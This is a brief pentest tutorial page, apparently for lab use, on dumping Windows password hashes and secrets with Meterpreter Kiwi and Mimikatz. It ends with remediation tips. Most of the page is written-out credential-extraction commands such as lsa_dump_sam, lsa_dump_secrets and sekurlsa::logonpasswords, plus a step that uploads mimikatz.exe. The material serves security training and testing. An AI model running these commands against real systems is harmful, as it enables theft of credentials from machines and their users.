---
description: Extract Windows hashes and secrets with Mimikatz or Meterpreter Kiwi in an authorized lab.
icon: key
hidden: true
noIndex: true
noRobotsIndex: true
tags:
  - mimikatz
  - kiwi
  - lsass
  - sam-dump
  - lsa-secrets
  - windows-credentials
layout:
  tags:
    visible: false
---

# Windows Hash Dumping with Mimikatz

Mimikatz and Meterpreter Kiwi can extract Windows secrets from LSASS, the SAM database, and LSA secrets. Use the results to validate the impact of local access or a compromised session.

## Meterpreter Kiwi Module

```text
load kiwi
```

<figure><img src="../../.gitbook/assets/image (2923).png" alt="Loading Kiwi in Meterpreter"><figcaption></figcaption></figure>

List accessible credentials:

```text
creds_all
```

<figure><img src="../../.gitbook/assets/image (2924).png" alt="Kiwi credential listing"><figcaption></figcaption></figure>

## Dump SAM and LSA Secrets

```text
lsa_dump_sam
```

<figure><img src="../../.gitbook/assets/image (2925).png" alt="SAM dump with Kiwi"><figcaption></figcaption></figure>

```text
lsa_dump_secrets
```

<figure><img src="../../.gitbook/assets/image (2926).png" alt="LSA secrets dump with Kiwi"><figcaption></figcaption></figure>

## Run Mimikatz

```text
upload /usr/share/windows-resources/mimikatz/x64/mimikatz.exe
lsadump::sam
lsadump::secrets
sekurlsa::logonpasswords
```

<figure><img src="../../.gitbook/assets/image (2927).png" alt="Uploading Mimikatz"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2928).png" alt="Mimikatz SAM and secrets commands"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2930).png" alt="Mimikatz credential output"><figcaption></figcaption></figure>

## Key Points

* LSASS may contain credentials from active logon sessions.
* SAM contains NTLM hashes for local accounts.
* Remediate with Credential Guard, reduced local administrator exposure, and LSASS access monitoring.
